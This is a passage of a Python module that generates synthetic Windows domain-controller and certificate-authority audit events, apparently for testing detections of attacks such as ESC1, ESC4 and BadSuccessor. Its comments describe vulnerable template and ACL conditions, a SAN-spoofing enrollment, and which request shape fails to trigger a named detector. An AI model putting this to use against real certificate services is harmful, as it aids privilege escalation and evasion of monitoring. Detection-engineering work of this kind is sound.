def _build_4742(user_info, config, *, target_computer_name, target_sid,
                sam_account_name, dns_host_name="-", spns="-",
                old_uac_value="-", new_uac_value="-", uac_control="-",
                allowed_to_delegate="-", sid_history="-",
                logon_id=None, ts=None) -> dict:
    """4742 – A computer account was changed (DC event).

    Generated alongside 5136 events when computer account attributes change.
    Unlike 5136, this shows the final-state values (not old→new pairs).
    Only changed attributes have non-"-" values.
    """
    dc_host = _get_dc_hostname(config)
    domain = _get_domain(config)
    event_data = {
        "TargetUserName":      target_computer_name,
        "TargetDomainName":    domain,
        "TargetSid":           target_sid,
        "SubjectUserSid":      _stable_user_sid(user_info["username"]),
        "SubjectUserName":     user_info["username"],
        "SubjectDomainName":   domain,
        "SubjectLogonId":      logon_id or _new_logon_id(),
        "PrivilegeList":       "-",
        "SamAccountName":      sam_account_name,
        "DisplayName":         "-",
        "UserPrincipalName":   "-",
        "HomeDirectory":       "-",
        "HomePath":            "-",
        "ScriptPath":          "-",
        "ProfilePath":         "-",
        "UserWorkstations":    "-",
        "PasswordLastSet":     "-",
        "AccountExpires":      "-",
        "PrimaryGroupId":      "-",
        "AllowedToDelegateTo": allowed_to_delegate,
        "OldUacValue":         old_uac_value,
        "NewUacValue":         new_uac_value,
        "UserAccountControl":  uac_control,
        "UserParameters":      "-",
        "SidHistory":          sid_history,
        "LogonHours":          "-",
        "DnsHostName":         dns_host_name,
        "ServicePrincipalNames": spns,
    }
    return _build_event(4742, dc_host, event_data, success=True, ts=ts)


def _build_4781(user_info, config, *, old_target_user_name, new_target_user_name,
                target_sid, target_domain=None, logon_id=None, ts=None) -> dict:
    """4781 – The name of an account was changed (DC event).

    This is the state-transition event Windows writes for a rename; it carries
    the old and new name on one record. Cortex's "Suspicious sAMAccountName
    change" analytic keys on it, not on the 4742 final-state event alone.
    """
    dc_host = _get_dc_hostname(config)
    domain = _get_domain(config)
    event_data = {
        "OldTargetUserName":   old_target_user_name,
        "NewTargetUserName":   new_target_user_name,
        "TargetDomainName":    target_domain or domain,
        "TargetSid":           target_sid,
        "SubjectUserSid":      _stable_user_sid(user_info["username"]),
        "SubjectUserName":     user_info["username"],
        "SubjectDomainName":   domain,
        "SubjectLogonId":      logon_id or _new_logon_id(),
        "PrivilegeList":       "-",
    }
    return _build_event(4781, dc_host, event_data, success=True, ts=ts)


# Well-known SIDs for privileged AD groups
_SID_DOMAIN_ADMINS     = f"{_SYNTH_DOMAIN_SID}-512"
_SID_ENTERPRISE_ADMINS = f"{_SYNTH_DOMAIN_SID}-519"
_SID_BUILTIN_ADMINS    = "S-1-5-32-544"

_PRIVILEGED_GROUPS = {
    "Domain Admins":     {"sid": _SID_DOMAIN_ADMINS,     "event_id": 4728, "remove_id": 4729, "scope": "global"},
    "Enterprise Admins": {"sid": _SID_ENTERPRISE_ADMINS, "event_id": 4756, "remove_id": 4757, "scope": "universal"},
    "Administrators":    {"sid": _SID_BUILTIN_ADMINS,    "event_id": 4732, "remove_id": 4733, "scope": "local"},
}

def _build_4728(user_info, config, *, member_name, member_sid,
                target_group="Domain Admins", target_sid=None,
                logon_id=None, ts=None) -> dict:
    """4728 – A member was added to a security-enabled global group (DC event)."""
    dc_host = _get_dc_hostname(config)
    domain = _get_domain(config)
    event_data = {
        "MemberName":         member_name,
        "MemberSid":          member_sid,
        "TargetUserName":     target_group,
        "TargetDomainName":   domain,
        "TargetSid":          target_sid or _SID_DOMAIN_ADMINS,
        "SubjectUserSid":     _stable_user_sid(user_info["username"]),
        "SubjectUserName":    user_info["username"],
        "SubjectDomainName":  domain,
        "SubjectLogonId":     logon_id or _new_logon_id(),
        "PrivilegeList":      "-",
    }
    return _build_event(4728, dc_host, event_data, success=True, ts=ts)


def _build_4732(user_info, config, *, member_name, member_sid,
                target_group="Administrators", target_sid=None,
                target_domain=None,
                logon_id=None, ts=None) -> dict:
    """4732 – A member was added to a security-enabled local group (DC event)."""
    dc_host = _get_dc_hostname(config)
    domain = _get_domain(config)
    event_data = {
        "MemberName":         member_name,
        "MemberSid":          member_sid,
        "TargetUserName":     target_group,
        "TargetDomainName":   target_domain or "Builtin",
        "TargetSid":          target_sid or _SID_BUILTIN_ADMINS,
        "SubjectUserSid":     _stable_user_sid(user_info["username"]),
        "SubjectUserName":    user_info["username"],
        "SubjectDomainName":  domain,
        "SubjectLogonId":     logon_id or _new_logon_id(),
        "PrivilegeList":      "-",
    }
    return _build_event(4732, dc_host, event_data, success=True, ts=ts)


def _local_machine_sid(host: str) -> str:
    """Stable machine-local SID for a member server.

    A local account lives in the machine's own SAM, so its SID is
    S-1-5-21-<machine domain>-<rid> and shares nothing with the AD domain SID.
    Derived from the host name so repeated runs keep the same identity.
    """
    h = uuid.uuid5(uuid.NAMESPACE_DNS, "localsid:" + host).int
    return "S-1-5-21-%d-%d-%d" % ((h >> 64) % 4_000_000_000,
                                  (h >> 32) % 4_000_000_000,
                                  h % 4_000_000_000)


def _rehost_to_endpoint(record: dict, host: str, **event_data_overrides) -> dict:
    """Re-log a DC-shaped account event on the member server that emitted it.

    The 4720/4732 builders log on the domain controller because they were written
    for domain accounts. A *local* account is audited by the member server
    itself: Computer is the endpoint and the account's TargetDomainName is the
    machine's short name, not the AD domain. EventData is corrected and the
    rendered message rebuilt so the two never disagree; the record number and
    LSASS PID are re-taken from the endpoint's own sequences.
    """
    event_data = dict(record["event_data"])
    event_data.update(event_data_overrides)
    out = dict(record)
    out["computer_name"] = host
    out["host_name"] = host
    out["event_data"] = event_data
    out["message"] = _format_message(int(record["event_id"]), event_data)
    out["record_id"] = str(_next_record_number(host))
    _pid_hex, proc_pid = _lsass_pid(host)
    out["process_pid"] = proc_pid
    return out


def _build_4756(user_info, config, *, member_name, member_sid,
                target_group="Enterprise Admins", target_sid=None,
                logon_id=None, ts=None) -> dict:
    """4756 – A member was added to a security-enabled universal group (DC event)."""
    dc_host = _get_dc_hostname(config)
    domain = _get_domain(config)
    event_data = {
        "MemberName":         member_name,
        "MemberSid":          member_sid,
        "TargetUserName":     target_group,
        "TargetDomainName":   domain,
        "TargetSid":          target_sid or _SID_ENTERPRISE_ADMINS,
        "SubjectUserSid":     _stable_user_sid(user_info["username"]),
        "SubjectUserName":    user_info["username"],
        "SubjectDomainName":  domain,
        "SubjectLogonId":     logon_id or _new_logon_id(),
        "PrivilegeList":      "-",
    }
    return _build_event(4756, dc_host, event_data, success=True, ts=ts)


def _build_4729(user_info, config, *, member_name, member_sid,
                target_group="Domain Admins", target_sid=None,
                logon_id=None, ts=None) -> dict:
    """4729 – A member was removed from a security-enabled global group (DC event)."""
    dc_host = _get_dc_hostname(config)
    domain = _get_domain(config)
    event_data = {
        "MemberName":         member_name,
        "MemberSid":          member_sid,
        "TargetUserName":     target_group,
        "TargetDomainName":   domain,
        "TargetSid":          target_sid or _SID_DOMAIN_ADMINS,
        "SubjectUserSid":     _stable_user_sid(user_info["username"]),
        "SubjectUserName":    user_info["username"],
        "SubjectDomainName":  domain,
        "SubjectLogonId":     logon_id or _new_logon_id(),
        "PrivilegeList":      "-",
    }
    return _build_event(4729, dc_host, event_data, success=True, ts=ts)


def _build_4733(user_info, config, *, member_name, member_sid,
                target_group="Administrators", target_sid=None,
                target_domain=None,
                logon_id=None, ts=None) -> dict:
    """4733 – A member was removed from a security-enabled local group (DC event)."""
    dc_host = _get_dc_hostname(config)
    domain = _get_domain(config)
    event_data = {
        "MemberName":         member_name,
        "MemberSid":          member_sid,
        "TargetUserName":     target_group,
        "TargetDomainName":   target_domain or domain,
        "TargetSid":          target_sid or _SID_BUILTIN_ADMINS,
        "SubjectUserSid":     _stable_user_sid(user_info["username"]),
        "SubjectUserName":    user_info["username"],
        "SubjectDomainName":  domain,
        "SubjectLogonId":     logon_id or _new_logon_id(),
        "PrivilegeList":      "-",
    }
    return _build_event(4733, dc_host, event_data, success=True, ts=ts)


def _build_4757(user_info, config, *, member_name, member_sid,
                target_group="Enterprise Admins", target_sid=None,
                logon_id=None, ts=None) -> dict:
    """4757 – A member was removed from a security-enabled universal group (DC event)."""
    dc_host = _get_dc_hostname(config)
    domain = _get_domain(config)
    event_data = {
        "MemberName":         member_name,
        "MemberSid":          member_sid,
        "TargetUserName":     target_group,
        "TargetDomainName":   domain,
        "TargetSid":          target_sid or _SID_ENTERPRISE_ADMINS,
        "SubjectUserSid":     _stable_user_sid(user_info["username"]),
        "SubjectUserName":    user_info["username"],
        "SubjectDomainName":  domain,
        "SubjectLogonId":     logon_id or _new_logon_id(),
        "PrivilegeList":      "-",
    }
    return _build_event(4757, dc_host, event_data, success=True, ts=ts)


_REMOVE_BUILDERS = {4729: _build_4729, 4733: _build_4733, 4757: _build_4757}
_ADD_BUILDERS    = {4728: _build_4728, 4732: _build_4732, 4756: _build_4756}


def _build_5136(user_info, config, *, object_dn, object_class, object_guid,
                attribute_name, attribute_value, attribute_syntax_oid="2.5.5.1",
                operation_type="%%14674", op_correlation_id=None,
                logon_id=None, ts=None) -> dict:
    """5136 – A directory service object was modified (DC event).

    Generated when an AD object attribute is changed.  Each attribute change
    produces a separate 5136; correlated modifications share the same
    OpCorrelationID.  For value changes, two events fire: %%14675 (Value
    Deleted) then %%14674 (Value Added).

    Key detection signal for dMSA/BadSuccessor: AttributeLDAPDisplayName =
    "msDS-ManagedAccountPrecededByLink" with a privileged account DN as value.
    """
    dc_host = _get_dc_hostname(config)
    domain = _get_domain(config)
    dns_domain = _get_dns_domain(config)
    event_data = {
        "OpCorrelationID":          op_correlation_id or _new_logon_guid(),
        "AppCorrelationID":         "-",
        "SubjectUserSid":           _stable_user_sid(user_info["username"]),
        "SubjectUserName":          user_info["username"],
        "SubjectDomainName":        domain,
        "SubjectLogonId":           logon_id or _new_logon_id(),
        "DSName":                   dns_domain,
        "DSType":                   "%%14676",
        "ObjectDN":                 object_dn,
        "ObjectGUID":               object_guid,
        "ObjectClass":              object_class,
        "AttributeLDAPDisplayName": attribute_name,
        "AttributeSyntaxOID":       attribute_syntax_oid,
        "AttributeValue":           attribute_value,
        "OperationType":            operation_type,
    }
    return _build_event(5136, dc_host, event_data, success=True, ts=ts)


def _build_5137(user_info, config, *, object_dn, object_class, object_guid,
                op_correlation_id=None, logon_id=None, ts=None) -> dict:
    """5137 – A directory service object was created (DC event).

    Generated when a new AD object is created.  For dMSA/BadSuccessor this
    fires when the attacker creates the msDS-DelegatedManagedServiceAccount
    object in an OU they have CreateChild permissions on.
    """
    dc_host = _get_dc_hostname(config)
    domain = _get_domain(config)
    dns_domain = _get_dns_domain(config)
    event_data = {
        "OpCorrelationID":    op_correlation_id or _new_logon_guid(),
        "AppCorrelationID":   "-",
        "SubjectUserSid":     _stable_user_sid(user_info["username"]),
        "SubjectUserName":    user_info["username"],
        "SubjectDomainName":  domain,
        "SubjectLogonId":     logon_id or _new_logon_id(),
        "DSName":             dns_domain,
        "DSType":             "%%14676",
        "ObjectDN":           object_dn,
        "ObjectGUID":         object_guid,
        "ObjectClass":        object_class,
    }
    return _build_event(5137, dc_host, event_data, success=True, ts=ts)


def _get_ca_hostname(config):
    """Return the FQDN of the Certificate Authority server."""
    cfg = _cf(config)
    ca = cfg.get("ca_hostname", "CA01")
    dns = _get_dns_domain(config)
    if "." in ca:
        return ca
    return f"{ca}.{dns}"


_CERT_TEMPLATES_NORMAL = [
    "User", "Machine", "WebServer", "DomainController",
    "SmartcardLogon", "EFS", "CodeSigning",
]

_CERT_TEMPLATES_VULNERABLE = [
    "ESC1-Vulnerable", "WebServerV2", "UserAuth-Legacy",
    "VPN-Certificate", "Workstation-Auth",
]


def _random_ski():
    """Generate a random Subject Key Identifier (20-byte hex)."""
    return " ".join(f"{random.randint(0,255):02x}" for _ in range(20))


# ── AD CS: shared field construction for the CA audit events ────────────────
# Ground truth for everything below: a real ca-sample.xml captured from the lab DC
# (DC1.lab.local, Windows Server 2019, CA "lab-DC1-CA") on 2026-11-20, holding one
# 4886, one 4887 and one 4898. Key facts that the previous builders got wrong:
#   * provider is Microsoft-Windows-Security-Auditing, Task 12805, Channel Security
#   * 4898 carries DCDNSName and no Subject* block at all
#   * TemplateContent is a decoded *text* dump (bare LF, leading blank line), not a
#     six-line colon-separated list
#   * SecurityDescriptor is SDDL followed by a blank line and a rendered ACE table
#   * RequestId/Requester/Attributes/... are the 4886/4887 fields; the template name
#     is its own CertificateTemplate field, never part of Attributes
_CA_ENROLL_RIGHT = "0e10c968-78fb-11d2-90d4-00c04f79dc55"  # Certificate-Enrollment
_CA_REQUEST_CSP = "Microsoft Enhanced Cryptographic Provider v1.0"
# Client OS build reported by the requester. Not read by any known detector; the
# captured sample (an enrollment from DC1 itself) reported 10.0.17763.2. Workstation
# requesters in this estate are Windows 10, so 10.0.19041.1 is used.
_CA_REQUEST_OS_VERSION = "10.0.19041.1"


def _ca_request_host(config, user_info):
    """The FQDN the CA records as the requesting machine (ccm in Attributes)."""
    hostname = user_info.get("hostname") or _get_ca_hostname(config)
    return _fqdn(hostname, config)


def _ca_request_attributes(config, user_info, *, template_name=None,
                           san_value=None, san_kind="upn", captured=False):
    """4886/4887/4888 Attributes — two shapes, both real.

    **default** (a `certreq -submit -attrib "CertificateTemplate:X\\nsan:upn=..."`
    enrollment echoes the CSR attribute block)::

        CertificateTemplate:UserAuth-Legacy
        san:upn=jdoe@examplecorp.local
        ccm=SALES-LT-001.examplecorp.local

    **captured** (a `Get-Certificate` / DCOM-RPC enrollment, captured verbatim on
    DC1.lab.local 2026-11-20): a cdc/rmd/ccm host triple with a leading newline and
    a blank line before ccm. The template is *not* in this string; it is the
    separate `CertificateTemplate` field.

    The tenant's "Suspicious privileged certificate request" analytic reads the
    template out of this attribute string. The captured shape does **not** fire it
    (probe at 2026-11-22 01:27Z, 0 alerts); the request-attribute shape does
    (alert 826337 at 02:20Z). The analytic also truncates the name at the hyphen
    ("UserAuth-Legacy" is reported as "UserAuth"), so it is a `\\w+`-style parse
    of `CertificateTemplate:` rather than a lookup of the dedicated field.
    """
    machine = _ca_request_host(config, user_info)
    if captured or not template_name:
        ca_host = _get_ca_hostname(config)
        return f"\ncdc:{ca_host}\nrmd:{ca_host}\n\nccm:{machine}"
    parts = [f"CertificateTemplate:{template_name}"]
    if san_value:
        parts.append(f"san:{san_kind}={san_value}")
    parts.append(f"ccm:{machine}")
    return "\n".join(parts)


def _ca_san_text(san_value, san_kind="upn"):
    """Render a CSR subjectAltName the way the CA prints it.

    The captured field ends with a bare LF, and the message renderer drops that
    trailing newline before adding its own CRLF.
    """
    if not san_value:
        return ""
    if san_kind == "upn":
        return f"Other Name:\n     Principal Name={san_value}\n"
    return f"DNS Name={san_value}\n"


def _ca_request_client_info(requester, machine, process):
    """4886 RequestClientInfo, captured shape (leading newline, tab-indented)."""
    return ("\n\tClientId: 0x5\n"
            f"\tUser: {requester}\n"
            f"\tMachine: {machine}\n"
            f"\tProcess: {process}")


def _ca_serial_for_request(req_id):
    """A 38-hex Windows certificate serial tied to the request id.

    Captured shape: '16' tag, 24 random hex characters, then the request id as
    12 zero-padded hex digits (…000000000004 for RequestId 4).
    """
    try:
        rid = int(req_id)
    except (TypeError, ValueError):
        rid = random.randint(1, 0xFFFFFF)
    return "16" + os.urandom(12).hex() + f"{rid:012x}"


def _ca_template_content(template_name, *, enrollee_supplies_subject,
                         schema_version="2", eku_oids=None):
    """Render the CA's 4898 TemplateContent text dump.

    Reproduces the captured layout: leading blank line, `flags = 0x…` followed by
    one decoded CT_FLAG_* line per set bit, one block per msPKI-* attribute, plain
    `name = value` lines, then the list-valued pKI attributes. Sections are
    separated by blank lines and every line ends in a bare LF (the captured field
    contains no CRLF at all).

    `msPKI-Certificate-Name-Flag = 0x1` with CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT is the
    literal ESC1 condition, and it is rendered exactly as the CA renders it.
    """
    eku_oids = eku_oids or [("1.3.6.1.5.5.7.3.2", "Client Authentication")]
    name_flag = 0x1 if enrollee_supplies_subject else 0x0
    name_lines = ("  CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT -- 0x1\n"
                  if enrollee_supplies_subject else "")
    eku_lines = "".join(f"  {oid} {name}\n" for oid, name in eku_oids)
    # 0x23a = ADD_EMAIL|PUBLISH_TO_DS|EXPORTABLE_KEY|AUTO_ENROLLMENT|ADD_TEMPLATE_NAME.
    # The captured default template also had IS_DEFAULT (0x10000); a template created
    # by hand for an ESC attack does not, so that bit is omitted here.
    return (
        "\n"
        "flags = 0x23a (570)\n"
        "  CT_FLAG_ADD_EMAIL -- 0x2\n"
        "  CT_FLAG_PUBLISH_TO_DS -- 0x8\n"
        "  CT_FLAG_EXPORTABLE_KEY -- 0x10 (16)\n"
        "  CT_FLAG_AUTO_ENROLLMENT -- 0x20 (32)\n"
        "  CT_FLAG_ADD_TEMPLATE_NAME -- 0x200 (512)\n"
        "\n"
        "msPKI-Private-Key-Flag = 0x10 (16)\n"
        "  CTPRIVATEKEY_FLAG_EXPORTABLE_KEY -- 0x10 (16)\n"
        "  CTPRIVATEKEY_FLAG_ATTEST_NONE -- 0x0\n"
        "  TEMPLATE_SERVER_VER_NONE<<CTPRIVATEKEY_FLAG_SERVERVERSION_SHIFT -- 0x0\n"
        "  TEMPLATE_CLIENT_VER_NONE<<CTPRIVATEKEY_FLAG_CLIENTVERSION_SHIFT -- 0x0\n"
        "\n"
        f"msPKI-Certificate-Name-Flag = 0x{name_flag:x} ({name_flag})\n"
        f"{name_lines}"
        "\n"
        "msPKI-Enrollment-Flag = 0x0\n"
        "\n"
        f"msPKI-Template-Schema-Version = {schema_version}\n"
        "\n"
        "revision = 7\n"
        "\n"
        "msPKI-Template-Minor-Revision = 3\n"
        "\n"
        "pKIDefaultKeySpec = 1\n"
        "\n"
        "pKIExpirationPeriod = 2 Years\n"
        "\n"
        "pKIOverlapPeriod = 6 Weeks\n"
        "\n"
        f"cn = {template_name}\n"
        "\n"
        f"distinguishedName = {template_name}\n"
        "\n"
        "pKIKeyUsage = a0\n"
        "\n"
        f"displayName = {template_name}\n"
        "\n"
        f"templateDescription = {template_name}\n"
        "\n"
        "pKIExtendedKeyUsage =\n"
        f"{eku_lines}"
        "\n"
        "pKIDefaultCSPs =\n"
        "  Microsoft Enhanced RSA and AES Cryptographic Provider\n"
        "\n"
        "msPKI-Supersede-Templates =\n"
        "\n"
        "msPKI-RA-Policies =\n"
        "\n"
        "msPKI-RA-Application-Policies =\n"
        "\n"
        "msPKI-Certificate-Policy =\n"
        "\n"
        "msPKI-Certificate-Application-Policy =\n"
        "\n"
        "pKICriticalExtensions =\n"
        "  2.5.29.15 Key Usage\n"
    )


def _ca_template_security_descriptor(config, *, enrollee_supplies_subject,
                                     authenticated_users_full_control=False):
    """Render a template SecurityDescriptor: SDDL, blank line, ACE table.

    Captured shape for the built-in User template: owner/group Enterprise Admins
    (<domain SID>-519), object-specific Enroll ACEs for DA/DU/EA, full-control ACEs
    for DA and EA, and Read for Authenticated Users. ESC1's missing half is an
    object-specific Enroll ACE for Authenticated Users, which this adds when
    `enrollee_supplies_subject` is true.

    `authenticated_users_full_control` is the ESC4 delta: AU is granted the same
    full-control ACE DA/EA hold. That is the "before/after" pair a 4900 carries.
    """
    sid = _SYNTH_DOMAIN_SID
    domain = _get_domain(config)
    owner = f"{sid}-519"  # Enterprise Admins, as captured
    oa = [f"(OA;;RPWPCR;{_CA_ENROLL_RIGHT};;DA)",
          f"(OA;;RPWPCR;{_CA_ENROLL_RIGHT};;DU)",
          f"(OA;;RPWPCR;{_CA_ENROLL_RIGHT};;{owner})"]
    if enrollee_supplies_subject:
        oa.append(f"(OA;;RPWPCR;{_CA_ENROLL_RIGHT};;AU)")
    au_ace = ("(A;;CCDCLCSWRPWPDTLOSDRCWDWO;;;AU)"
              if authenticated_users_full_control
              else "(A;;LCRPLORC;;;AU)")
    sddl = (f"O:{owner}G:{owner}D:PAI" + "".join(oa) +
            "(A;;CCDCLCSWRPWPDTLOSDRCWDWO;;;DA)"
            f"(A;;CCDCLCSWRPWPDTLOSDRCWDWO;;;{owner})"
            f"{au_ace}")

    table = [
        f"Allow\t{domain}\\Domain Admins\n\tEnroll\n",
        f"Allow\t{domain}\\Domain Users\n\tEnroll\n",
        f"Allow\t{domain}\\Enterprise Admins\n\tEnroll\n",
    ]
    if enrollee_supplies_subject:
        table.append(f"Allow\t{domain}\\Authenticated Users\n\tEnroll\n")
    table.extend([
        f"Allow(0x000f00ff)\t{domain}\\Domain Admins\n\tFull Control\n",
        f"Allow(0x000f00ff)\t{domain}\\Enterprise Admins\n\tFull Control\n",
    ])
    if authenticated_users_full_control:
        table.append("Allow(0x000f00ff)\tNT AUTHORITY\\Authenticated Users\n"
                     "\tFull Control\n")
    else:
        table.append("Allow(0x00020094)\tNT AUTHORITY\\Authenticated Users\n\tRead\n")
    return sddl + "\n\n" + "".join(table)


def _build_4898(user_info, config, *, template_name, enrollee_supplies_subject=True,
                schema_version="2", template_version="100.2", template_oid=None,
                ts=None) -> dict:
    """4898 - Certificate Services loaded a template (CA event).

    Rebuilt 2026-11-20 against a real 4898 captured from DC1.lab.local. 4898 is the
    CA's "template loaded" record and the only event that hands a detector the
    template's *contents* rather than its DN: `msPKI-Certificate-Name-Flag = 0x1`
    (CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT) inside Template Content is the literal ESC1
    condition.

    EventData is exactly the captured set, in captured order:
        TemplateInternalName, TemplateVersion, TemplateSchemaVersion, TemplateOID,
        TemplateDSObjectFQDN, DCDNSName, TemplateContent, SecurityDescriptor

    TemplateOID is a single space when the template has no OID (as captured for the
    schema-V1 User template); generated templates here are schema V2 and carry one.

    Still unverified: whether the tenant's ESC1 detector parses this text layout.
    The field names and the layout itself are no longer guesses.
    """
    ca_host = _get_ca_hostname(config)
    dns_domain = _get_dns_domain(config)
    base_dn = ",".join(f"DC={p}" for p in dns_domain.split("."))

    oid = template_oid
    if oid is None:
        if str(schema_version) == "1":
            oid = " "
        else:
            oid = (f"1.3.6.1.4.1.311.21.8.{random.randint(1000000, 9999999)}."
                   f"{random.randint(1000000, 9999999)}")

    event_data = {
        "TemplateInternalName":   template_name,
        "TemplateVersion":        template_version,
        "TemplateSchemaVersion":  schema_version,
        "TemplateOID":            oid,
        "TemplateDSObjectFQDN":   (f"CN={template_name},CN=Certificate Templates,"
                                   f"CN=Public Key Services,CN=Services,"
                                   f"CN=Configuration,{base_dn}"),
        "DCDNSName":              ca_host,
        "TemplateContent":        _ca_template_content(
            template_name,
            enrollee_supplies_subject=enrollee_supplies_subject,
            schema_version=schema_version),
        "SecurityDescriptor":     _ca_template_security_descriptor(
            config, enrollee_supplies_subject=enrollee_supplies_subject),
    }
    return _build_event(4898, ca_host, event_data, success=True, ts=ts)



def _build_4899(user_info, config, *, template_name, old_content, new_content,
                schema_version="2", template_version="100.2",
                template_oid=None, ts=None) -> dict:
    """4899 – A Certificate Services template was updated (CA event).

    This is the CA's record of a template *content* change: the before/after
    template flags, EKUs and enrollment settings. 4898 says what a template looks
    like when it is loaded; 4899 says someone just changed it, which is the only
    CA-side evidence that a template was armed (for example by flipping
    msPKI-Certificate-Name-Flag to 0x1).

    XSIAM's event-collection reference lists 4899 for "Suspicious certificate
    template modification" (the ESC4 detector) alongside 4900 and 4662.

    EventData follows 4898's captured six fields, then the slot order the
    published 4899 message template addresses (`Old Template Content: %8`,
    `New Template Content: %7`)::

        TemplateInternalName, TemplateVersion, TemplateSchemaVersion, TemplateOID,
        TemplateDSObjectFQDN, DCDNSName, NewTemplateContent, OldTemplateContent

    The first six names are ground truth from the captured 4898; the Old/New pair
    is inferred from that message template, since no 4899 has ever been emitted
    here (see docs/modules/windows.md).
    """
    ca_host = _get_ca_hostname(config)
    dns_domain = _get_dns_domain(config)
    base_dn = ",".join(f"DC={p}" for p in dns_domain.split("."))
    event_data = {
        "TemplateInternalName":   template_name,
        "TemplateVersion":        template_version,
        "TemplateSchemaVersion":  schema_version,
        "TemplateOID":            template_oid or (
            f"1.3.6.1.4.1.311.21.8.{random.randint(1000000, 9999999)}."
            f"{random.randint(1000000, 9999999)}"),
        "TemplateDSObjectFQDN":   (f"CN={template_name},CN=Certificate Templates,"
                                   f"CN=Public Key Services,CN=Services,"
                                   f"CN=Configuration,{base_dn}"),
        "DCDNSName":              _get_dc_hostname(config),
        "NewTemplateContent":     new_content,
        "OldTemplateContent":     old_content,
    }
    return _build_event(4899, ca_host, event_data, success=True, ts=ts)


def _build_4900(user_info, config, *, template_name, old_content, new_content,
                old_security_descriptor, new_security_descriptor,
                schema_version="2", template_version="100.2",
                template_oid=None, ts=None) -> dict:
    """4900 – Certificate Services template security was updated (CA event).

    Windows writes this when the *ACL* on a certificate template changes. It is
    the CA-side twin of the DC's 5136 nTSecurityDescriptor record, and it is the
    one event that carries the old and new SDDL side by side — which is exactly
    what an ESC4 analytic needs in order to say a template was made exploitable
    rather than merely edited.

    EventData follows the published 4900 message template's slot order
    (`New Template Content: %7`, `New Security Descriptor: %8`,
    `Old Template Content: %9`, `Old Security Descriptor: %10`)::

        TemplateInternalName, TemplateVersion, TemplateSchemaVersion, TemplateOID,
        TemplateDSObjectFQDN, DCDNSName, NewTemplateContent, NewSecurityDescriptor,
        OldTemplateContent, OldSecurityDescriptor

    Names after the captured 4898 six are inferred; Microsoft publishes no
    per-event page for 4900.
    """
    ca_host = _get_ca_hostname(config)
    dns_domain = _get_dns_domain(config)
    base_dn = ",".join(f"DC={p}" for p in dns_domain.split("."))
    event_data = {
        "TemplateInternalName":   template_name,
        "TemplateVersion":        template_version,
        "TemplateSchemaVersion":  schema_version,
        "TemplateOID":            template_oid or (
            f"1.3.6.1.4.1.311.21.8.{random.randint(1000000, 9999999)}."
            f"{random.randint(1000000, 9999999)}"),
        "TemplateDSObjectFQDN":   (f"CN={template_name},CN=Certificate Templates,"
                                   f"CN=Public Key Services,CN=Services,"
                                   f"CN=Configuration,{base_dn}"),
        "DCDNSName":              _get_dc_hostname(config),
        "NewTemplateContent":     new_content,
        "NewSecurityDescriptor":  new_security_descriptor,
        "OldTemplateContent":     old_content,
        "OldSecurityDescriptor":  old_security_descriptor,
    }
    return _build_event(4900, ca_host, event_data, success=True, ts=ts)


def _build_4886(user_info, config, *, template_name, request_id=None,
                san_override=None, san_kind="upn", subject_dn=None,
                client_process="certreq.exe", ts=None) -> dict:
    """4886 – Certificate Services received a certificate request (CA event).

    EventData and ordering taken from a real 4886 captured on DC1.lab.local
    (2026-11-20). The requested template is its own `CertificateTemplate` field;
    a request-supplied subject/SAN appears in `Subject`/`SubjectAlternativeName`.

    `Attributes` carries the request-attribute block (`CertificateTemplate:X`,
    `san:...`, `ccm:...`), not the captured cdc/rmd/ccm-only triple: the tenant's
    privileged-certificate analytic parses *that* string. See
    `_ca_request_attributes`.
    """
    ca_host = _get_ca_hostname(config)
    domain = _get_domain(config)
    req_id = str(request_id or random.randint(100, 99999))
    requester = f"{domain}\\{user_info['username']}"
    machine = _ca_request_host(config, user_info)
    event_data = {
        "RequestId":              req_id,
        "Requester":              requester,
        "Attributes":             _ca_request_attributes(
            config, user_info, template_name=template_name,
            san_value=san_override, san_kind=san_kind),
        "Subject":                subject_dn or "",
        "SubjectAlternativeName": _ca_san_text(san_override, san_kind),
        "CertificateTemplate":    template_name,
        "RequestOSVersion":       _CA_REQUEST_OS_VERSION,
        "RequestCSPProvider":     _CA_REQUEST_CSP,
        "RequestClientInfo":      _ca_request_client_info(requester, machine,
                                                          client_process),
        "AuthenticationService":  "NTLM",
        "AuthenticationLevel":    "Privacy",
        "DCOMorRPC":              "DCOM",
    }
    return _build_event(4886, ca_host, event_data, success=True, ts=ts)


def _build_4887(user_info, config, *, template_name, request_id=None,
                san_override=None, san_kind="upn", subject_dn=None,
                serial_number=None, client_process="certreq.exe", ts=None) -> dict:
    """4887 – Certificate Services approved and issued a certificate (CA event).

    EventData and ordering taken from a real 4887 captured on DC1.lab.local
    (2026-11-20). Adds Disposition/SKI/Subject/SAN/SerialNumber to the 4886 set and
    drops the request-only *CSR fields.

    `Attributes` carries the request-attribute block (see `_ca_request_attributes`);
    the tenant analytic reads the template from it.
    """
    ca_host = _get_ca_hostname(config)
    domain = _get_domain(config)
    dns_domain = _get_dns_domain(config)
    req_id = str(request_id or random.randint(100, 99999))
    requester = f"{domain}\\{user_info['username']}"
    base_dn = ",".join(f"DC={p}" for p in dns_domain.split("."))
    subj = subject_dn or f"CN={user_info['username']},CN=Users,{base_dn}"
    event_data = {
        "RequestId":              req_id,
        "Requester":              requester,
        "Attributes":             _ca_request_attributes(
            config, user_info, template_name=template_name,
            san_value=san_override, san_kind=san_kind),
        "Disposition":            "3",
        "SubjectKeyIdentifier":   _random_ski(),
        "Subject":                subj,
        "SubjectAlternativeName": _ca_san_text(san_override, san_kind),
        "CertificateTemplate":    template_name,
        "SerialNumber":           serial_number or _ca_serial_for_request(req_id),
        "AuthenticationService":  "NTLM",
        "AuthenticationLevel":    "Privacy",
        "DCOMorRPC":              "DCOM",
    }
    return _build_event(4887, ca_host, event_data, success=True, ts=ts)


def _build_4888(user_info, config, *, template_name, request_id=None,
                san_override=None, san_kind="upn", subject_dn=None,
                client_process="certreq.exe", ts=None) -> dict:
    """4888 – Certificate Services denied a certificate request (CA event).

    Not captured here; field names and ordering follow its captured siblings 4886
    and 4887 (4888 is the denial counterpart and carries no SKI or serial).
    """
    ca_host = _get_ca_hostname(config)
    domain = _get_domain(config)
    dns_domain = _get_dns_domain(config)
    req_id = str(request_id or random.randint(100, 99999))
    requester = f"{domain}\\{user_info['username']}"
    base_dn = ",".join(f"DC={p}" for p in dns_domain.split("."))
    subj = subject_dn or f"CN={user_info['username']},CN=Users,{base_dn}"
    event_data = {
        "RequestId":              req_id,
        "Requester":              requester,
